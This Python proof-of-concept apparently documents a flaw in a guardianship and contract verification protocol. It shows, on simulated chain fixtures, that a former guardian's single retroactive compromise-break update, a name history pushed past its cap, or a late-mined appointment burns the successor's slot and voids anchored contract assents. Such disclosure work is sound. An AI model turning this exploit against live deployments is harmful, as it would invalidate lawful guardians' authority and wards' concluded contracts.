#!/usr/bin/env python3
"""PoC GUARD-01 — a FORMER guardian retroactively burns the slot of his SUCCESSOR (and voids
already-anchored ward contracts) with one self-signed on-chain `0x0b(role=grant, h_c <= h_appointment)`.

Claim
-----
The slot walk re-verifies EVERY earlier tenure of a slot before it can reach the current one
(`initial_vacant -> 0x12 G1 -> active -> vacant -> 0x0d G2 -> 0x0e -> active`).  Each step requires the
*incoming guardian's* `seallink-assent/1`, evaluated at the appointment height but bounded by that guardian's
**retroactive** `0x0b` compromise break (`reg_h <= h_c <= inclusion_height`).  A failed step is `contested_burned`
(terminal for the slot inside the revision).  Therefore the ex-guardian G1 (e.g. a parent stripped of parental
rights) — a party with NO remaining authority — can at any later time publish a single owner-authored
`0x0b(grant, h_c <= h_app(G1))` on HIS OWN name and thereby:
  (1) turn the slot `contested_burned` for every verifier (cold or stateful), killing the lawfully appointed
      successor G2 (`GUARDIAN_INACTIVE`) until the institutions run `0x0f(new_vacant)` + `0x0d` + `0x0e`
      (>= 2 appointment delays, each up to 65535 blocks);
  (2) retroactively and PERMANENTLY invalidate every ward contract assent that was anchored (0x01 + 0x07) during
      G2's tenure — the historical evaluation "at h_anchor" now sees slot 1 burned, although nothing G2 signed
      was ever compromised.  `retain_active` in later roster revisions carries the burn forward.

Normative citations (tag v1.0.0-draft.19)
-----------------------------------------
- spec/SPEC-04-origin-and-guardianship.md:130  "Incoming guardian `seallink-assent/1` ... MUST additionally enforce
  `0x0b` compromise breaks ... on the incoming guardian."
- spec/SPEC-04-origin-and-guardianship.md:138,140  slot table: valid 0x12 "+ guardian assent" -> active, "Any other
  confirmed spend of `vacant_utxo`" -> `contested_burned` (recovery only via 0x0f).
- spec/SPEC-05-contracts-and-credentials.md:104  `0x0b` frame `reg_h <= h_c <= inclusion_height` (guardian's `grant`
  role explicitly in scope).
- spec/SPEC-05-contracts-and-credentials.md:45  promise: "subsequent `0x0f` roster revisions or guardian key rotations
  NEVER break already-concluded contracts"; spec/SPEC-04-origin-and-guardianship.md:108 (same promise).
- tools/seallink_verifier.py:4703  `_verify_guardian_incoming_assent`: `_is_policy_compromised_at(..., eval_h_g = h_stx)`
- tools/seallink_verifier.py:6817-6822  failed incoming assent on 0x12 -> `contested_burned` (6890-6895 for 0x0d)
- tools/seallink_verifier.py:3071-3119  `_compromised_breaks` collected from ALL confirmed updates (not capped by at_height)
- tools/seallink_verifier.py:7183-7189  `retain_active` of a slot that is not `active` in R -> `contested_burned` in R+1

Trigger B (no `0x0b` at all): the same burn happens when the ex-guardian's registration lineage merely grows beyond the
consensus cap `max_name_history_entries = 16384` — `resolve_name(..., at_height = h_app)` refuses
`NAME_HISTORY_UNAVAILABLE` on the TOTAL lineage length (tools/seallink_verifier.py:2964) before it selects the historical
entry, so 16385 ordinary updates made years after he left the slot have the same retroactive effect.

Trigger C (no adversary at all): the incoming assent must be fresh at the CONFIRMING block (`issued_at <= MTP + 7200`
and `MTP < expires_at`, lifetime <= 72 h, tools/seallink_verifier.py:4653-4660).  A `0x12`/`0x0d` transaction that is
mined after the 72-hour window (fee congestion, miner censorship, slow multi-party PSBT signing) has irrevocably spent
the vacant UTXO and the slot is `contested_burned` instead of merely "not appointed" — same terminal burn, same
`0x0f` + `0x0d` + `0x0e` recovery.

Scenario (published `vectors/trace-02-guardian-succession-assent.json`, untouched except for ADDED chain facts)
----------------------------------------------------------------------------------------------------------------
h=749020 0x12 parent-a active in slot 1 -> h=749100 halted/vacant -> h=749110 0x0d carol -> h=749260 0x0e carol active
-> h=749300 0x0f roster rev 2 (retain_active carol, eff 749444) -> h=749500 0x01 anchors the ward assent approved by
carol -> h=749510 0x07 anchors the contract.  Much later (h=750000) ex-guardian parent-a publishes 0x0b(grant,
h_c=749020) on id/parent-a.
"""
from __future__ import annotations

import argparse
import copy
import json
import os
import sys


def _repo_root(start: str) -> str:
    cur = os.path.abspath(start)
    while True:
        if os.path.exists(os.path.join(cur, "tools", "seallink_verifier.py")):
            return cur
        nxt = os.path.dirname(cur)
        if nxt == cur:
            raise SystemExit("repo root not found")
        cur = nxt


ap = argparse.ArgumentParser()
ap.add_argument("--repo", default=None)
args = ap.parse_args()
ROOT = args.repo or _repo_root(os.path.dirname(__file__))
sys.path.insert(0, os.path.join(ROOT, "tools"))
sys.dont_write_bytecode = True

import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

t2 = json.load(open(os.path.join(ROOT, "vectors", "trace-02-guardian-succession-assent.json")))
verifier = sv.Tier1Verifier(trusted_origin_issuer_pins=t2["trusted_origin_issuer_pins"])
bundle = {
    "origin": t2["origin"]["object"],
    "origin_anchor_txid": t2["origin_anchor_txid"],
    "name_binding": t2["name_binding"]["object"],
    "name_binding_txid": t2["name_binding_txid"],
    "guardian_records": [
        t2["stage_0_initial_activation"]["guardian_record"]["object"],
        t2["stage_1_appointment"]["guardian_record"]["object"],
    ],
    "guardian_assents": [
        t2["stage_0_initial_activation"]["guardian_assent"]["object"],
        t2["stage_1_appointment"]["guardian_assent"]["object"],
    ],
    "roster_records": [t2["roster_transition"]["roster_record"]["object"]],
    "initial_guardian_disclosures": {"1": t2["initial_guardian_1_disclosure"]},
    "opened_majority_unix": t2["majority_disclosure"]["majority_obj"]["majority_unix"],
    "majority_salt_hex": t2["majority_disclosure"]["salt_hex"],
}
contract = t2["contract"]["object"]
carol_assent = next(a for a in t2["assent_verdicts"] if a["id"] == "active-successor-guardian-admitted")["assent"]["object"]


def h32(tag: str) -> str:
    return sl.sha256(("guard-01:" + tag).encode()).hex()


def add_block(cs: dict, height: int) -> str:
    bh = h32(f"block:{height}")
    cs["blocks"][bh] = height
    return bh


def add_anchor_tx(cs: dict, tag: str, height: int, action: int, commitment: str) -> str:
    """Confirmed Witness-Profile-W transaction carrying one zero-value SLNK OP_RETURN frame."""
    fund_txid, txid = h32(tag + ":fund"), h32(tag)
    spk_p2wpkh = (b"\x00\x14" + sl.hash160(bytes.fromhex(sv._DEFAULT_SEGWIT_PK_HEX))).hex()
    bh_f = add_block(cs, height - 1) if (height - 1) not in cs["blocks"].values() else next(k for k, v in cs["blocks"].items() if v == height - 1)
    cs["txs"][fund_txid] = {
        "block_hash": bh_f, "block_time": 1795220000, "confirmed_height": height - 1,
        "inputs": [sv.make_segwit_input(h32(tag + ":coin"), 0)],
        "outputs": {"0": {"script_pubkey_hex": spk_p2wpkh, "spent_by_txid": txid, "value_sat": 10000}},
    }
    bh = add_block(cs, height)
    cs["txs"][txid] = {
        "block_hash": bh, "block_time": 1795220000, "confirmed_height": height,
        "inputs": [sv.make_segwit_input(fund_txid, 0)],
        "outputs": {"0": {"script_pubkey_hex": sl.encode_opreturn(action, commitment).hex(), "value_sat": 0}},
    }
    return txid


# ---------------------------------------------------------------- baseline chain: trace-02 + 0x01/0x07 anchors
base = copy.deepcopy(t2["chain_state"])
assent_anchor = add_anchor_tx(base, "assent-0x01", 749500, 0x01, sl.content_addr(carol_assent))
contract_anchor = add_anchor_tx(base, "contract-0x07", 749510, 0x07, sl.object_id(contract))

# ---------------------------------------------------------------- attack chain: + ONE 0x0b update on id/parent-a
H_APP_G1 = 749020           # confirmed height of parent-a's 0x12 initial activation in trace-02
H_BREAK = 750000            # inclusion height of the ex-guardian's 0x0b (long after he left the slot at 749100)
attack = copy.deepcopy(base)
pa = attack["names"]["id/parent-a"]
prev_u = pa["updates"][-1]
pa_grant_xonly = bundle["guardian_assents"][0]["signatures"]["policy"]["pks"][0]
name_input = {"txid": prev_u["txid"], "vout": prev_u["vout"]}
break_doc = {
    "compromised_policy": {"m": 1, "pks": [pa_grant_xonly]},
    "genesis": attack["genesis"],
    "h_c": H_APP_G1,
    "issuer": {"name": "id/parent-a", "registration": pa["registration"]},
    "name_input": name_input,
    "role": "grant",
    "type": "seallink-credential-break/1",
}
owner_spk = sl.compile_script_policy(prev_u["owner_policy"])[0]
pa["updates"].append({
    "block_hash": add_block(attack, H_BREAK),
    "block_time": 1795220000,
    "confirmed_height": H_BREAK,
    "op": "NAME_UPDATE",
    "owner_policy": copy.deepcopy(prev_u["owner_policy"]),
    "output_script_hex": sl.encode_name_output(
        "NAME_UPDATE", owner_spk, name=b"id/parent-a", value=sl.jcs_encode({"link": {"grant": pa_grant_xonly}})
    ).hex(),
    "opreturn_hex": sl.encode_opreturn(0x0B, sl.signing_digest(break_doc).hex(), h_c=H_APP_G1).hex(),
    "prev_input": {"sighash_bytes": [1], "txid": name_input["txid"], "vout": name_input["vout"],
                   "witness_policy": copy.deepcopy(prev_u["owner_policy"])},
    "txid": h32("parent-a-0x0b"),
    "vout": 0,
})


# ---------------------------------------------------------------- trigger B: ex-guardian's lineage grows past the cap
CAP = verifier.max_history_steps
attack_b = copy.deepcopy(base)
pb = attack_b["names"]["id/parent-a"]
prev_b = pb["updates"][-1]
by_h = {v: k for k, v in attack_b["blocks"].items()}
n_add = CAP + 1 - len(pb["updates"])
for i in range(n_add):
    hh = 749600 + (i * 999) // n_add          # all confirmed >= 749600, i.e. long after he left the slot at 749100
    if hh not in by_h:
        by_h[hh] = add_block(attack_b, hh)
    upd = {
        "block_hash": by_h[hh], "block_time": 1795220000, "confirmed_height": hh, "op": "NAME_UPDATE",
        "output_script_hex": prev_b["output_script_hex"], "owner_policy": prev_b["owner_policy"],
        "prev_input": {"sighash_bytes": [1], "txid": prev_b["txid"], "vout": prev_b["vout"], "witness_policy": prev_b["owner_policy"]},
        "txid": h32(f"parent-a-renewal-{i}"), "vout": 0,
    }
    pb["updates"].append(upd)
    prev_b = upd


def slot1(cs: dict, **kw) -> str:
    st, err = verifier.verify_origin_and_status(bundle, sv.ChainView(copy.deepcopy(cs)), **kw)
    return err or f"{st['slots'][1]['state']}" + (f"({st['slots'][1].get('guardian_name')})" if st["slots"][1].get("guardian_name") else "")


def live(cs: dict):
    r = verifier.verify_assent(carol_assent, contract, bundle, sv.ChainView(copy.deepcopy(cs)))
    return r.verdict, r.refusal_code


def anchored(cs: dict):
    r = verifier.verify_assent(
        carol_assent, contract, bundle, sv.ChainView(copy.deepcopy(cs)),
        contract_anchor_txid=contract_anchor, assent_anchor_txid=assent_anchor,
    )
    return r.verdict, r.refusal_code


print("ex-guardian           : id/parent-a (slot 1, 0x12 @749020, halted @749100) — no authority since 749100")
print("current guardian      : id/guardian-carol (slot 1, 0x0d @749110, 0x0e @749260, retain_active in rev 2)")
print(f"attack                : ONE owner-authored NAME_UPDATE on id/parent-a @ {H_BREAK} with 0x0b(grant, h_c={H_APP_G1})")
print()
rows = [
    ("slot 1 at tip", slot1(base), slot1(attack)),
    ("slot 1 at historical h=749600 (< 0x0b inclusion)", slot1(base, at_height=749600, at_time=1795220000), slot1(attack, at_height=749600, at_time=1795220000)),
    ("live ward assent approved by carol", live(base), live(attack)),
    ("ANCHORED ward assent (0x01@749500, 0x07@749510)", anchored(base), anchored(attack)),
]
for label, b, a in rows:
    print(f"{label:52s} before: {b!s:38s} after: {a!s}")

rows_b = [
    ("slot 1 at tip", slot1(attack_b)),
    ("live ward assent approved by carol", live(attack_b)),
    ("ANCHORED ward assent (0x01@749500, 0x07@749510)", anchored(attack_b)),
]
print(f"\ntrigger B                 : NO 0x0b — id/parent-a's lineage simply holds {len(pb['updates'])} entries (> cap {CAP}), all added at h >= 749600")
for label, a in rows_b:
    print(f"{label:52s} after: {a!s}")

# ---------------------------------------------------------------- trigger C: 0x12 mined after the 72 h assent window
import build_refusal_matrix as rm  # noqa: E402  (base ward fixture + its deterministic keys; nothing is written)

of = rm._base_origin_fixture()
v_c = sv.Tier1Verifier(trusted_origin_issuer_pins=of["trusted_origin_issuer_pins"])
tx12 = next(t for t in of["chain"]["txs"].values()
            if any(o.get("script_pubkey_hex", "").startswith("6a05534c4e4b12") for o in (t.get("outputs") or {}).values())
            or str(t.get("opreturn_hex", "")).startswith("6a05534c4e4b12"))
mtp12 = int(tx12["block_time"])
g1_assent_p = of["origin_bundle"]["guardian_assents"][0]["payload"]


def slot1_with_assent_window(issued_at: int, expires_at: int) -> str:
    ob_c = copy.deepcopy(of["origin_bundle"])
    ob_c["guardian_assents"] = [sl.sign_envelope({**g1_assent_p, "issued_at": issued_at, "expires_at": expires_at}, [of["_keys"]["g1_gr"]["sk"]])]
    st_c, err_c = v_c.verify_origin_and_status(ob_c, sv.ChainView(copy.deepcopy(of["chain"])))
    return err_c or st_c["slots"][1]["state"]


c_fresh = slot1_with_assent_window(mtp12 - 3600, mtp12 + 3600)
c_late = slot1_with_assent_window(mtp12 - 80 * 3600, mtp12 - 8 * 3600)     # guardian assented 80 h before the block; 72 h validity
print(f"\ntrigger C                 : 0x12 confirmed at block MTP {mtp12} (suite base ward fixture, slot 1)")
print(f"{'assent valid at the confirming block':52s} slot 1: {c_fresh}")
print(f"{'assent issued 80 h earlier (expired 8 h before block)':52s} slot 1: {c_late}")

ok = (
    c_fresh == "active" and c_late == "contested_burned"
    and rows[0][1].startswith("active(id/guardian-carol)") and rows[0][2] == "contested_burned"
    and rows[1][1].startswith("active(id/guardian-carol)") and rows[1][2] == "contested_burned"
    and rows[2][1] == ("ADMIT", None) and rows[2][2] == ("REFUSE", "GUARDIAN_INACTIVE")
    and rows[3][1] == ("ADMIT", None) and rows[3][2] == ("REFUSE", "GUARDIAN_INACTIVE")
    and rows_b[0][1] == "contested_burned"
    and rows_b[1][1] == ("REFUSE", "GUARDIAN_INACTIVE") and rows_b[2][1] == ("REFUSE", "GUARDIAN_INACTIVE")
)
print()
if ok:
    print("CONFIRMED: a former guardian's single retroactive 0x0b(grant) on his own name (or merely >16384 updates of it) burns "
          "the slot of his lawfully appointed successor and voids an already-anchored ward contract assent (ADMIT -> GUARDIAN_INACTIVE)")
    sys.exit(0)
print("NOT REPRODUCED: slot/assent verdicts did not change as claimed")
sys.exit(1)
